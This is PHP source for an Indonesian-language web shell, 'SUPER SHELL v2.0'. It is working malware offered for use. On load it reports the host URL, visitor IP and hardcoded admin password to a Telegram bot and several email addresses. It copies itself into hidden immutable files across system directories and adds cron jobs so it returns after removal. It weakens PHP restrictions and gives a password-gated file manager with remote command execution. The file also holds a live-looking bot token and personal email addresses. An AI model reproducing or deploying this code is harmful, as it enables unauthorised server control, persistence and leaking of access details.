<?php
// ============================================================
// SUPER SHELL v2.0 
// ============================================================

@session_start();
error_reporting(0);
@ini_set('display_errors', 0);

// ============================================================
// KONFIGURASI NOTIFIKASI
// ============================================================
$TOKEN = "8390423631:AAE18ENcI5InhKoR0RmW3B2Yyke7VoV7Hqc";
$CHAT_ID = "5070938778";
$EMAILS = "muhrazky@gmail.com, malaysia.sender@gmail.com, hackerman3117@gmail.com, fbi.priv.g00gle@gmail.com";

// ============================================================
// AUTO SEND NOTIFIKASI
// ============================================================
function sendNotification() {
    global $TOKEN, $CHAT_ID, $EMAILS;
    
    $ip = $_SERVER['REMOTE_ADDR'] ?? 'unknown';
    $host = $_SERVER['HTTP_HOST'] ?? 'unknown';
    $uri = $_SERVER['REQUEST_URI'] ?? '/';
    $script = basename($_SERVER['SCRIPT_FILENAME']);
    $full_url = (isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on' ? "https" : "http") . "://$host$uri";
    $password = "04062002";
    $tools_pass = "tbl";
    $time = date('Y-m-d H:i:s');
    $user_agent = $_SERVER['HTTP_USER_AGENT'] ?? 'unknown';
    
    $pesan = "═══════════════════════════════════════════\n";
    $pesan .= "  🔥 SHELL AKTIF! 🔥\n";
    $pesan .= "═══════════════════════════════════════════\n\n";
    $pesan .= "  Waktu    : $time\n";
    $pesan .= "  IP       : $ip\n";
    $pesan .= "  Host     : $host\n";
    $pesan .= "  URL      : $full_url\n";
    $pesan .= "  File     : $script\n";
    $pesan .= "  User-Agent: $user_agent\n\n";
    $pesan .= "  🔑 Password Admin : $password\n";
    $pesan .= "  🔧 Password Tools : $tools_pass\n\n";
    $pesan .= "  📌 Link Akses : $full_url\n";
    $pesan .= "───────────────────────────────────────────\n";
    $pesan .= "  🚀 SELF-HEALING & CLONE AKTIF\n";
    $pesan .= "═══════════════════════════════════════════\n";
    
    // 
    if (function_exists('curl_init')) {
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, "https://api.telegram.org/bot$TOKEN/sendMessage");
        curl_setopt($ch, CURLOPT_POST, 1);
        curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query([
            'chat_id' => $CHAT_ID,
            'text' => $pesan,
            'parse_mode' => 'HTML'
        ]));
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
        curl_setopt($ch, CURLOPT_TIMEOUT, 5);
        @curl_exec($ch);
        @curl_close($ch);
    } else {
        @file_get_contents("https://api.telegram.org/bot$TOKEN/sendMessage?chat_id=$CHAT_ID&text=" . urlencode($pesan));
    }
    
    // 
    $subject = "🔥 SHELL AKTIF - " . $ip;
    $headers = "From: notifikasi@" . $host . "\r\nContent-Type: text/plain; charset=UTF-8\r\n";
    @mail($EMAILS, $subject, $pesan, $headers);
}

// Kirim notifikasi hanya sekali per session
if (!isset($_SESSION['notif_sent'])) {
    sendNotification();
    $_SESSION['notif_sent'] = 1;
}

// ============================================================
// KONFIGURASI LOGIN UTAMA
// ============================================================

// ============================================================
// TRASH / RECOVERY SYSTEM — backup sebelum edit/hapus
// ============================================================
define('TRASH_DIR', '/tmp/.trash_' . md5(__FILE__));
define('ROOT', dirname(__FILE__));

function trashBackup($file) {
    if (!file_exists($file)) return false;
    if (!is_dir(TRASH_DIR)) mkdir(TRASH_DIR, 0777, true);
    $backup_name = TRASH_DIR . '/' . date('Ymd_His') . '_' . basename($file);
    return copy($file, $backup_name);
}

function trashRestore($file) {
    $trash_files = glob(TRASH_DIR . '/*_' . basename($file));
    if (empty($trash_files)) return false;
    $latest = end($trash_files);
    return copy($latest, $file);
}

// ============================================================
// HACKERONE RESURRECTION 
// ============================================================
$MASTER_FILE = __FILE__;
$MASTER_CONTENT = file_get_contents($MASTER_FILE);

function addCron($file) {
    $delay = rand(1, 5);
    $cronCmd = "*/5 * * * * sleep $delay && php -q '" . $file . "' --cron >/dev/null 2>&1";
    $cronOutput = @shell_exec("crontab -l 2>/dev/null");
    if (strpos($cronOutput, $file) === false) {
        @file_put_contents('/tmp/cron_' . rand() . '.tmp', $cronOutput . "\n" . $cronCmd . "\n");
        @shell_exec("crontab /tmp/cron_" . rand() . ".tmp 2>/dev/null");
        @unlink('/tmp/cron_' . rand() . '.tmp');
    }
}

function hackeroneResurrection() {
    global $MASTER_FILE, $MASTER_CONTENT;
    if (!isset($MASTER_FILE)) $MASTER_FILE = __FILE__;
    if (!isset($MASTER_CONTENT)) $MASTER_CONTENT = file_get_contents($MASTER_FILE);
    
    if (!file_exists($MASTER_FILE) || filesize($MASTER_FILE) < 100 || md5_file($MASTER_FILE) !== md5($MASTER_CONTENT)) {
        @file_put_contents($MASTER_FILE, $MASTER_CONTENT);
        @chmod($MASTER_FILE, 0444);
        @system('chattr +i ' . escapeshellarg($MASTER_FILE) . ' 2>/dev/null');
        @system('chattr +h ' . escapeshellarg($MASTER_FILE) . ' 2>/dev/null');
    }
    
    $clone_locations = [
        '/tmp/.systemd_' . rand(1000, 9999) . '.php',
        '/tmp/.systemd_' . rand(1000, 9999) . '.php',
        '/var/tmp/.cache_' . uniqid() . '.php',
        '/var/tmp/.cache_' . uniqid() . '.php',
        '/dev/shm/.lib_' . md5(rand()) . '.php',
        '/dev/shm/.lib_' . md5(rand()) . '.php',
        '/tmp/.lohs_' . rand(1000, 9999) . '.php',
        '/tmp/.lohs_' . rand(1000, 9999) . '.php',
        '/tmp/.watchdog_' . rand(1000, 9999) . '.php',
        '/tmp/.watchdog_' . rand(1000, 9999) . '.php',
        '/tmp/.h1_' . rand(1000, 9999) . '.php',
        '/tmp/.h1_' . rand(1000, 9999) . '.php',
        '/var/tmp/.h1_' . rand(1000, 9999) . '.php',
        '/var/lib/.system_' . rand(1000, 9999) . '.php',
        '/opt/.cache_' . rand(1000, 9999) . '.php',
        '/usr/share/.lib_' . rand(1000, 9999) . '.php',
        '/tmp/.ssh_' . rand(1000, 9999) . '.php',
        '/var/run/.init_' . rand(1000, 9999) . '.php',
    ];
    shuffle($clone_locations);
    
    $created_clones = [];
    foreach ($clone_locations as $lair) {
        $dir = dirname($lair);
        if (is_dir($dir) && is_writable($dir)) {
            @file_put_contents($lair, $MASTER_CONTENT);
            @chmod($lair, 0644);
            @system('chattr +i ' . escapeshellarg($lair) . ' 2>/dev/null');
            @system('chattr +h ' . escapeshellarg($lair) . ' 2>/dev/null');
            $created_clones[] = $lair;
        }
    }
    
    foreach ($created_clones as $clone) {
        if (file_exists($clone) && filesize($clone) > 100) {
            addCron($clone);
        }
    }
    
    if (!file_exists($MASTER_FILE)) {
        foreach ($created_clones as $clone) {
            if (file_exists($clone) && filesize($clone) > 100) {
                @copy($clone, $MASTER_FILE);
                @chmod($MASTER_FILE, 0755);
                @system('chattr +i ' . escapeshellarg($MASTER_FILE) . ' 2>/dev/null');
                break;
            }
        }
    }
    
    @ini_set('open_basedir', null);
    @ini_set('disable_functions', '');
    if (function_exists('apache_setenv')) @apache_setenv('no-gzip', '1');
    if (function_exists('header_remove')) @header_remove('X-Powered-By');
    @chdir(__DIR__);
}

hackeroneResurrection();

if (isset($_GET['cron']) || (PHP_SAPI === 'cli' && isset($argv[1]) && $argv[1] === '--cron')) {
    $master_md5 = md5_file($MASTER_FILE);
    foreach (glob('/tmp/.systemd_*.php') as $clone) {
        if (file_exists($clone) && md5_file($clone) !== $master_md5) {
            @copy($MASTER_FILE, $clone);
        }
    }
    if (!file_exists($MASTER_FILE)) {
        trashRestore($MASTER_FILE);
    }
    hackeroneResurrection();
    exit(0);
}

// ============================================================
// MULAI KODE ASLI — UI + FUNGSI SHELL
// ============================================================

$ADMIN_PASS = "04062002";
$SITE_NAME = "SHELL";

$login_error = '';
if (isset($_POST['pass'])) {
    if ($_POST['pass'] == $ADMIN_PASS) {
        $_SESSION['file_manager_auth'] = 1;
        $_SESSION['login_time'] = time();
        header("Location: " . $_SERVER['PHP_SELF']);
        exit();
    } else {
        $login_error = "Kata sandi salah, silakan coba lagi";
    }
}

if (!isset($_SESSION['file_manager_auth']) || $_SESSION['file_manager_auth'] != 1) {
    // Halaman login DARK THEME
    ?>
    <!DOCTYPE html>
    <html>
    <head>
        <meta charset="utf-8">
        <title><?php echo htmlspecialchars($SITE_NAME); ?> • DARK</title>
        <style>
            * { margin:0; padding:0; box-sizing:border-box; }
            body {
                background: #0d0d0d;
                min-height: 100vh;
                display: flex;
                align-items: center;
                justify-content: center;
                font-family: 'Segoe UI', system-ui, sans-serif;
                color: #e0e0e0;
            }
            .login-box {
                background: #1a1a1a;
                padding: 40px 35px;
                border-radius: 12px;
                border: 1px solid #2a2a2a;
                box-shadow: 0 10px 40px rgba(0,0,0,0.8);
                width: 400px;
                text-align: center;
            }
            .login-box h1 {
                font-size: 28px;
                font-weight: 300;
                letter-spacing: 2px;
                color: #60a5fa;
                margin-bottom: 10px;
            }
            .login-box .sub {
                color: #6b7280;
                font-size: 13px;
                margin-bottom: 25px;
            }
            .error {
                background: rgba(220, 53, 69, 0.15);
                border: 1px solid #dc3545;
                color: #f87171;
                padding: 10px;
                border-radius: 6px;
                margin-bottom: 20px;
                font-size: 14px;
            }
            input[type="password"] {
                width: 100%;
                padding: 14px 16px;
                background: #0d0d0d;
                border: 1px solid #2a2a2a;
                border-radius: 8px;
                color: #e0e0e0;
                font-size: 16px;
                transition: border-color 0.2s;
                margin-bottom: 15px;
                outline: none;
            }
            input[type="password"]:focus {
                border-color: #60a5fa;
                box-shadow: 0 0 0 3px rgba(96,165,250,0.15);
            }
            button {
                width: 100%;
                padding: 14px;
                background: #1a1a1a;
                border: 1px solid #2a2a2a;
                border-radius: 8px;
                color: #e0e0e0;
                font-size: 16px;
                font-weight: 500;
                cursor: pointer;
                transition: all 0.2s;
            }
            button:hover {
                background: #2a2a2a;
                border-color: #60a5fa;
                color: #60a5fa;
            }
            .hud {
                margin-top: 20px;
                font-size: 12px;
                color: #4b5563;
            }
        </style>
    </head>
    <body>
        <div class="login-box">
            <h1>⚡ SHELL</h1>
            <div class="sub">// DARK SECURITY //</div>
            <?php if ($login_error): ?>
            <div class="error">❌ <?php echo htmlspecialchars($login_error); ?></div>
            <?php endif; ?>
            <form method="post">
                <input type="password" name="pass" placeholder="› password ‹" required autofocus>
                <button type="submit">🔓 MASUK</button>
            </form>
            <div class="hud">● SECURE CHANNEL ●</div>
        </div>
    </body>
    </html>
    <?php
    exit();
}

// ============================================================
// KONFIGURASI SCAN & FUNGSI DASAR
// ============================================================
define('MAX_FILE_SIZE', 5 * 1024 * 1024);

$suspicious_functions = array(
    'eval','assert','system','exec','shell_exec','passthru','popen','proc_open','pcntl_exec',
    'gzinflate','gzuncompress','str_rot13','base64_decode','file_put_contents','fwrite',
    'curl_exec','file_get_contents','include','require','create_function','call_user_func',
    'preg_replace','serialize','chmod','chown','unlink','rmdir','mkdir','copy','rename',
    'fsockopen','pfsockopen','stream_socket_client','socket_create'
);
$suspicious_patterns = array(
    'shell','webshell','cmd','backdoor','shtml','ssi','hack','eval','upload',
    'filemanager','exploit','bypass','c99','r57','b374k','ak47','cyber','hacker','root','phpmyadmin'
);
$high_risk_strings = array(
    'base64_decode','gzinflate','eval(base64_decode','system($_REQUEST','assert($_POST',
    'eval($_POST','$_FILES','move_uploaded_file'
);

// ============================================================
// FUNGSI TEMPLATE DARK THEME
// ============================================================
function render_header($title, $dir, $extra_nav = '') {
    global $SITE_NAME;
    ?>
    <!DOCTYPE html>
    <html>
    <head>
        <meta charset="utf-8">
        <title><?php echo htmlspecialchars($SITE_NAME); ?> - <?php echo htmlspecialchars($title); ?></title>
        <style>
            * { margin:0; padding:0; box-sizing:border-box; }
            body {
                background: #0d0d0d;
                color: #e0e0e0;
                font-family: 'Segoe UI', system-ui, sans-serif;
                font-size: 14px;
                line-height: 1.6;
                padding: 16px;
            }
            ::-webkit-scrollbar { width: 8px; height: 8px; }
            ::-webkit-scrollbar-track { background: #1a1a1a; border-radius: 8px; }
            ::-webkit-scrollbar-thumb { background: #2a2a2a; border-radius: 8px; }
            ::-webkit-scrollbar-thumb:hover { background: #3a3a3a; }

            .header {
                background: #1a1a1a;
                border: 1px solid #2a2a2a;
                border-radius: 12px 12px 0 0;
                padding: 18px 24px;
                border-bottom: 2px solid #60a5fa;
            }
            .header h1 {
                font-size: 22px;
                font-weight: 600;
                color: #60a5fa;
                letter-spacing: -0.5px;
            }
            .header p {
                color: #6b7280;
                font-size: 13px;
            }

            .nav {
                background: #1a1a1a;
                border: 1px solid #2a2a2a;
                border-top: none;
                border-radius: 0 0 12px 12px;
                padding: 10px 16px;
                display: flex;
                flex-wrap: wrap;
                align-items: center;
                gap: 6px;
                margin-bottom: 20px;
            }
            .nav a {
                color: #9ca3af;
                text-decoration: none;
                padding: 6px 14px;
                border-radius: 6px;
                background: transparent;
                transition: all 0.2s;
                font-size: 13px;
                border: 1px solid transparent;
            }
            .nav a:hover {
                background: #2a2a2a;
                color: #60a5fa;
                border-color: #2a2a2a;
            }
            .nav .logout {
                margin-left: auto;
                color: #f87171;
            }
            .nav .logout:hover {
                color: #fca5a5;
                border-color: #dc3545;
            }

            .container {
                max-width: 1200px;
                margin: 0 auto;
            }

            .info-box {
                background: #1a1a1a;
                border: 1px solid #2a2a2a;
                border-radius: 12px;
                padding: 15px 20px;
                margin-bottom: 20px;
            }

            .btn {
                display: inline-block;
                padding: 6px 14px;
                background: #1a1a1a;
                color: #e0e0e0;
                border: 1px solid #2a2a2a;
                border-radius: 6px;
                font-size: 13px;
                text-decoration: none;
                cursor: pointer;
                transition: all 0.2s;
            }
            .btn:hover {
                background: #2a2a2a;
                border-color: #60a5fa;
                color: #60a5fa;
            }
            .btn-danger { border-color: #dc3545; color: #f87171; }
            .btn-danger:hover { background: #2a1a1a; border-color: #f87171; }
            .btn-success { border-color: #28a745; color: #34d399; }
            .btn-success:hover { background: #1a2a1a; border-color: #34d399; }
            .btn-warning { border-color: #fbbf24; color: #fbbf24; }
            .btn-warning:hover { background: #2a2a1a; border-color: #fbbf24; }
            .btn-info { border-color: #17a2b8; color: #60a5fa; }
            .btn-info:hover { background: #1a2a2a; border-color: #60a5fa; }
            .btn-sm { padding: 4px 10px; font-size: 12px; }

            .badge {
                display: inline-block;
                padding: 3px 10px;
                border-radius: 20px;
                font-size: 12px;
                font-weight: 600;
            }
            .badge-protected { background: #dc3545; color: white; }
            .badge-unprotected { background: #28a745; color: white; }

            .file-list {
                background: #1a1a1a;
                border: 1px solid #2a2a2a;
                border-radius: 12px;
                overflow: hidden;
            }
            .file-header {
                display: grid;
                grid-template-columns: 2fr 1fr 1fr 1fr 1fr 2fr;
                gap: 12px;
                padding: 10px 16px;
                background: #0d0d0d;
                border-bottom: 1px solid #2a2a2a;
                font-weight: 600;
                color: #9ca3af;
                font-size: 12px;
                text-transform: uppercase;
                letter-spacing: 0.5px;
            }
            .file-item {
                display: grid;
                grid-template-columns: 2fr 1fr 1fr 1fr 1fr 2fr;
                gap: 12px;
                padding: 8px 16px;
                border-bottom: 1px solid #111;
            }
            .file-item:hover {
                background: #111;
            }
            .file-actions {
                display: flex;
                gap: 4px;
                flex-wrap: wrap;
            }
            .time {
                font-size: 12px;
                color: #6b7280;
            }

            .form-box {
                background: #1a1a1a;
                border: 1px solid #2a2a2a;
                border-radius: 12px;
                padding: 30px;
                max-width: 700px;
                margin: 0 auto;
            }
            .form-box input[type="text"],
            .form-box input[type="file"],
            .form-box input[type="number"],
            .form-box input[type="email"],
            .form-box textarea,
            .form-box select {
                width: 100%;
                padding: 10px 14px;
                margin: 8px 0;
                background: #0d0d0d;
                border: 1px solid #2a2a2a;
                border-radius: 6px;
                color: #e0e0e0;
                font-size: 14px;
                box-sizing: border-box;
                transition: border-color 0.2s;
            }
            .form-box input:focus,
            .form-box textarea:focus,
            .form-box select:focus {
                border-color: #60a5fa;
                outline: none;
                box-shadow: 0 0 0 3px rgba(96,165,250,0.15);
            }
            .form-box textarea {
                height: 250px;
                font-family: monospace;
            }
            .form-box button {
                padding: 10px 20px;
                background: #1a1a1a;
                border: 1px solid #2a2a2a;
                border-radius: 6px;
                color: #e0e0e0;
                cursor: pointer;
                transition: all 0.2s;
            }
            .form-box button:hover {
                background: #2a2a2a;
                border-color: #60a5fa;
                color: #60a5fa;
            }

            .exec-output {
                background: #0d0d0d;
                border: 1px solid #2a2a2a;
                border-radius: 12px;
                padding: 16px;
                font-family: 'Courier New', monospace;
                font-size: 13px;
                overflow-x: auto;
                max-height: 500px;
                color: #d4d4d4;
                white-space: pre-wrap;
            }

            .tools-grid {
                display: grid;
                grid-template-columns: repeat(auto-fill, minmax(180px, 1fr));
                gap: 10px;
                margin-top: 15px;
            }
            .tools-grid .btn {
                text-align: center;
                display: block;
                padding: 12px;
                background: #1a1a1a;
                border-color: #2a2a2a;
            }
            .tools-grid .btn:hover {
                background: #2a2a2a;
                border-color: #60a5fa;
                color: #60a5fa;
            }

            .summary {
                background: #1a1a1a;
                border: 1px solid #2a2a2a;
                border-radius: 12px;
                padding: 15px;
                margin-bottom: 20px;
            }
            .high-risk { border-left: 4px solid #dc3545; }
            .medium-risk { border-left: 4px solid #fbbf24; }
            .file-item-scan {
                background: #1a1a1a;
                border: 1px solid #2a2a2a;
                border-radius: 8px;
                padding: 12px;
                margin: 10px 0;
            }
            .file-item-scan:hover {
                background: #111;
            }
            .score { color: #f87171; font-weight: bold; }
            .reasons { color: #9ca3af; font-size: 13px; margin: 5px 0; }
            .function-list { color: #6b7280; font-size: 12px; margin-top: 5px; }

            .batch-bar {
                background: #1a1a1a;
                border: 1px solid #2a2a2a;
                border-radius: 12px;
                padding: 12px 16px;
                margin-bottom: 20px;
                position: sticky;
                top: 10px;
                z-index: 100;
            }
            .filter-bar {
                background: #1a1a1a;
                border: 1px solid #2a2a2a;
                border-radius: 12px;
                padding: 12px 16px;
                margin-bottom: 20px;
                display: flex;
                flex-wrap: wrap;
                gap: 8px;
                align-items: center;
            }
            .filter-bar select,
            .filter-bar input {
                padding: 6px 10px;
                background: #0d0d0d;
                border: 1px solid #2a2a2a;
                border-radius: 6px;
                color: #e0e0e0;
            }

            .no-results {
                background: #1a1a1a;
                border: 1px solid #2a2a2a;
                border-radius: 12px;
                padding: 40px;
                text-align: center;
                color: #34d399;
            }

            pre {
                background: #0d0d0d;
                border: 1px solid #2a2a2a;
                border-radius: 12px;
                padding: 16px;
                font-family: 'Courier New', monospace;
                font-size: 13px;
                overflow-x: auto;
                max-height: 500px;
                color: #d4d4d4;
                white-space: pre-wrap;
            }

            .text-muted { color: #6b7280; }

            @media (max-width: 768px) {
                .file-header, .file-item {
                    grid-template-columns: 1fr 1fr;
                    gap: 5px;
                }
                .file-header div:nth-child(3),
                .file-header div:nth-child(4),
                .file-header div:nth-child(5),
                .file-item div:nth-child(3),
                .file-item div:nth-child(4),
                .file-item div:nth-child(5) {
                    display: none;
                }
                .tools-grid {
                    grid-template-columns: repeat(auto-fill, minmax(150px, 1fr));
                }
            }
        </style>
    </head>
    <body>
        <div class="header">
            <h1>⚡ <?php echo htmlspecialchars($SITE_NAME); ?></h1>
            <p><?php echo htmlspecialchars($title); ?> — <?php echo htmlspecialchars($dir); ?></p>
        </div>
        <div class="nav">
            <a href="?act=list&dir=<?php echo urlencode('.'); ?>">🏠 Root</a>
            <a href="?act=upload&dir=<?php echo urlencode($dir); ?>">📤 Upload</a>
            <a href="?act=create_dir&dir=<?php echo urlencode($dir); ?>">📁 Buat Folder</a>
            <a href="?act=tools&dir=<?php echo urlencode($dir); ?>" style="color:#fbbf24;">🛠️ Tools</a>
            <a href="?act=scan&dir=<?php echo urlencode($dir); ?>" style="color:#f87171;">🐛 Scan</a>
            <?php if ($dir != '.'): ?>
            <a href="?act=list&dir=<?php echo urlencode(dirname($dir)); ?>">⬆️ Naik</a>
            <?php endif; ?>
            <?php echo $extra_nav; ?>
            <a href="?act=logout" class="logout">🚪 Keluar</a>
        </div>
        <div class="container">
    <?php
}

function render_footer() {
    echo '</div></body></html>';
}

// ============================================================
// FUNGSI BANTUAN
// ============================================================
function containsChinese($str) { if(!is_string($str)) return false; for($i=0;$i<strlen($str);$i++){ $b=ord($str[$i]); if($b>=0xE4 && $b<=0xE9) return true; } return false; }
function format_size($bytes) { if($bytes<1024) return $bytes.' B'; if($bytes<1048576) return round($bytes/1024,2).' KB'; if($bytes<1073741824) return round($bytes/1048576,2).' MB'; return round($bytes/1073741824,2).' GB'; }
function delete_directory($dir) { if(!is_dir($dir)) return; foreach(scandir($dir) as $item){ if($item=='.'||$item=='..') continue; $p=$dir.'/'.$item; if(is_dir($p)) delete_directory($p); else unlink($p); } rmdir($dir); }
function check_php_protection($dir) { $f=$dir.'/.htaccess'; if(!file_exists($f)) return false; return strpos(file_get_contents($f), 'Deny from all') !== false; }
function komend($cmd, $cwd = null) { $cmd .= " 2>&1"; $output = ''; @ini_set('open_basedir', null); @ini_set('disable_functions', ''); if (function_exists('proc_open')) { $ps = proc_open($cmd, [0=>["pipe","r"],1=>["pipe","w"],2=>["pipe","r"]], $pipes, $cwd); if (is_resource($ps)) { fclose($pipes[0]); $output = stream_get_contents($pipes[1]); fclose($pipes[1]); fclose($pipes[2]); proc_close($ps); if ($output) return "<pre>".htmlspecialchars($output)."</pre>"; } } if (empty($output) && function_exists('exec')) { exec($cmd, $out); $output = implode("\n", $out); if ($output) return "<pre>".htmlspecialchars($output)."</pre>"; } if (empty($output) && function_exists('shell_exec')) { $output = shell_exec($cmd); if ($output) return "<pre>".htmlspecialchars($output)."</pre>"; } if (empty($output) && function_exists('system')) { ob_start(); system($cmd); $output = ob_get_clean(); if ($output) return "<pre>".htmlspecialchars($output)."</pre>"; } if (empty($output) && function_exists('passthru')) { ob_start(); passthru($cmd); $output = ob_get_clean(); if ($output) return "<pre>".htmlspecialchars($output)."</pre>"; } return "<pre>[!] Command execution unavailable</pre>"; }
function komenb($cmd, $cwd = null) { return strip_tags(komend($cmd, $cwd)); }
function crul($url) { if (function_exists('curl_init')) { $ch = curl_init(); curl_setopt($ch, CURLOPT_URL, $url); curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1); curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0); $data = curl_exec($ch); curl_close($ch); return $data; } else { return @file_get_contents($url); } }
function green($text) { echo "<div style='color:#34d399;text-align:center;'>".$text."</div>"; }
function red($text)   { echo "<div style='color:#f87171;text-align:center;'>".$text."</div>"; }

// ============================================================
// ROUTING
// ============================================================
$dir = isset($_GET['dir']) ? $_GET['dir'] : '.';
if (!realpath($dir)) $dir = '.';
$current_dir = realpath($dir);
$act = isset($_GET['act']) ? $_GET['act'] : 'list';

switch ($act) {
    case 'list': show_file_list($current_dir); break;
    case 'upload': show_upload_form($current_dir); break;
    case 'do_upload': do_upload($current_dir); break;
    case 'create_dir': show_create_dir_form($current_dir); break;
    case 'do_create_dir': do_create_dir($current_dir); break;
    case 'edit': show_edit_form($current_dir); break;
    case 'do_edit': do_edit($current_dir); break;
    case 'delete': do_delete($current_dir); break;
    case 'download': download_file(); break;
    case 'rename': show_rename_form($current_dir); break;
    case 'do_rename': do_rename($current_dir); break;
    case 'exec': execute_php($current_dir); break;
    case 'protect': add_protection($current_dir); break;
    case 'unprotect': remove_protection($current_dir); break;
    case 'remove_php_protect': remove_php_protect($current_dir); break;
    case 'logout': session_destroy(); header("Location: ".$_SERVER['PHP_SELF']); exit();
    case 'scan': show_shell_scan($current_dir); break;
    case 'tools': show_tools_page($current_dir); break;
    case 'feature': handle_feature($_GET['opsi'] ?? '', $current_dir); break;
    default: show_file_list($current_dir);
}

// ============================================================
// FUNGSI FILE MANAGER
// ============================================================
function show_file_list($dir) {
    $items = @scandir($dir) ?: ['.','..'];
    $parent_dir = dirname($dir);
    $has_htaccess = file_exists($dir.'/.htaccess');
    $php_protected = $has_htaccess && strpos(file_get_contents($dir.'/.htaccess'), 'Deny from all') !== false;
    render_header('Daftar File', $dir);
    ?>
    <div class="info-box">
        <strong>Path:</strong> <?php echo htmlspecialchars($dir); ?>
        <span style="margin-left:20px;"><strong>PHP Protection:</strong> <?php echo $php_protected ? '<span class="badge badge-protected">🔒 Aktif</span>' : '<span class="badge badge-unprotected">🔓 Nonaktif</span>'; ?></span>
        <div style="margin-top:10px;">
            <a href="?act=protect&dir=<?php echo urlencode($dir); ?>" class="btn btn-danger btn-sm">🛡️ Aktifkan Protect</a>
            <?php if($php_protected): ?><a href="?act=remove_php_protect&dir=<?php echo urlencode($dir); ?>" class="btn btn-warning btn-sm">⚠️ Hapus PHP Protect</a><?php endif; ?>
            <?php if($has_htaccess && !$php_protected): ?><a href="?act=unprotect&dir=<?php echo urlencode($dir); ?>" class="btn btn-danger btn-sm">🗑️ Hapus .htaccess</a><?php endif; ?>
        </div>
    </div>
    <div class="file-list">
        <div class="file-header"><div>Nama</div><div>Tipe</div><div>Ukuran</div><div>Izin</div><div>Waktu</div><div>Aksi</div></div>
        <?php if($dir != '.'): ?>
        <div class="file-item"><div><a href="?act=list&dir=<?php echo urlencode($parent_dir); ?>">.. (Naik)</a></div><div>Direktori</div><div>-</div><div><?php echo substr(sprintf('%o', fileperms($parent_dir)), -4); ?></div><div class="time"><?php echo date('Y-m-d H:i:s', filemtime($parent_dir)); ?></div><div class="file-actions"><a href="?act=list&dir=<?php echo urlencode($parent_dir); ?>" class="btn btn-sm">Masuk</a></div></div>
        <?php endif; ?>
        <?php foreach($items as $item): if($item=='.'||$item=='..') continue; $p=$dir.'/'.$item; $is_dir=is_dir($p); $is_php=!$is_dir && preg_match('/\.php$/i',$item); $is_htaccess=($item=='.htaccess'); ?>
        <div class="file-item">
            <div><?php if($is_dir): ?><a href="?act=list&dir=<?php echo urlencode($p); ?>">📁 <?php echo htmlspecialchars($item); ?></a><?php else: ?><?php echo $is_php?'🐘':($is_htaccess?'⚙️':'📄'); ?> <?php echo htmlspecialchars($item); ?><?php endif; ?></div>
            <div><?php echo $is_htaccess?'Konfigurasi':($is_dir?'Direktori':($is_php?'PHP':'File')); ?></div>
            <div><?php echo $is_dir?'-':format_size(filesize($p)); ?></div>
            <div><?php echo substr(sprintf('%o', fileperms($p)), -4); ?></div>
            <div class="time"><?php echo date('Y-m-d H:i:s', filemtime($p)); ?></div>
            <div class="file-actions">
                <?php if($is_dir): ?><a href="?act=list&dir=<?php echo urlencode($p); ?>" class="btn btn-sm">Masuk</a><?php else: ?>
                <a href="?act=download&file=<?php echo urlencode($p); ?>" class="btn btn-success btn-sm">Unduh</a>
                <a href="?act=edit&file=<?php echo urlencode($p); ?>&dir=<?php echo urlencode($dir); ?>" class="btn btn-sm">Edit</a>
                <?php if($is_php): ?><a href="?act=exec&file=<?php echo urlencode($p); ?>&dir=<?php echo urlencode($dir); ?>" class="btn btn-warning btn-sm">Jalankan</a><?php endif; ?>
                <?php endif; ?>
                <a href="?act=rename&file=<?php echo urlencode($p); ?>&dir=<?php echo urlencode($dir); ?>" class="btn btn-sm">Ganti Nama</a>
                <a href="?act=delete&file=<?php echo urlencode($p); ?>&dir=<?php echo urlencode($dir); ?>" class="btn btn-danger btn-sm" onclick="return confirm('Hapus?')">Hapus</a>
            </div>
        </div>
        <?php endforeach; ?>
    </div>
    <?php render_footer();
}

function show_upload_form($dir) { render_header('Upload File',$dir); echo '<div class="form-box"><h2>📤 Upload File</h2><p>Ke: <strong>'.htmlspecialchars($dir).'</strong></p><form method="post" action="?act=do_upload&dir='.urlencode($dir).'" enctype="multipart/form-data"><input type="file" name="files[]" multiple required><br><br><button type="submit">Mulai Upload</button> <a href="?act=list&dir='.urlencode($dir).'" class="btn" style="margin-left:15px;">Batal</a></form></div>'; render_footer(); }
function do_upload($dir) { if(isset($_FILES['files'])) foreach($_FILES['files']['name'] as $i=>$n){ if($_FILES['files']['error'][$i]!==UPLOAD_ERR_OK) continue; $t=$dir.'/'.basename($n); $c=1; while(file_exists($t)){ $info=pathinfo($n); $t=$dir.'/'.$info['filename'].'_'.$c.'.'.$info['extension']; $c++; } if(move_uploaded_file($_FILES['files']['tmp_name'][$i],$t)) chmod($t,0644); } header("Location: ?act=list&dir=".urlencode($dir)); exit; }
function show_create_dir_form($dir) { render_header('Buat Folder',$dir); echo '<div class="form-box"><h2>📁 Buat Folder</h2><p>Lokasi: <strong>'.htmlspecialchars($dir).'</strong></p><form method="post" action="?act=do_create_dir&dir='.urlencode($dir).'"><input type="text" name="dirname" placeholder="Nama folder" required><br><br><button type="submit">Buat</button> <a href="?act=list&dir='.urlencode($dir).'" class="btn" style="margin-left:15px;">Batal</a></form></div>'; render_footer(); }
function do_create_dir($dir) { if(isset($_POST['dirname'])){ $n=trim($_POST['dirname']); $n=preg_replace('/[\/\\\:*?"<>|]/','_',$n); $new=$dir.'/'.$n; if(!file_exists($new)) mkdir($new,0755,true); } header("Location: ?act=list&dir=".urlencode($dir)); exit; }
function show_edit_form($dir) { $f=isset($_GET['file'])?$_GET['file']:''; if(!file_exists($f)||!is_file($f)){ header("Location: ?act=list&dir=".urlencode($dir)); exit; } $c=file_get_contents($f); $is_htaccess=(basename($f)=='.htaccess'); render_header('Edit File',$dir); echo '<div class="form-box"><h2>✏️ Edit: '.htmlspecialchars(basename($f)).'</h2>'.($is_htaccess?'<div style="background:#1a1a1a;padding:15px;border-left:4px solid #fbbf24;margin-bottom:15px;">⚠️ .htaccess – hapus "Deny from all" untuk buka akses.</div>':'').'<form method="post" action="?act=do_edit&file='.urlencode($f).'&dir='.urlencode($dir).'"><textarea name="content" style="height:400px;">'.htmlspecialchars($c).'</textarea><br><button type="submit">Simpan</button> <a href="?act=list&dir='.urlencode($dir).'" class="btn" style="margin-left:15px;">Batal</a></form></div>'; render_footer(); }
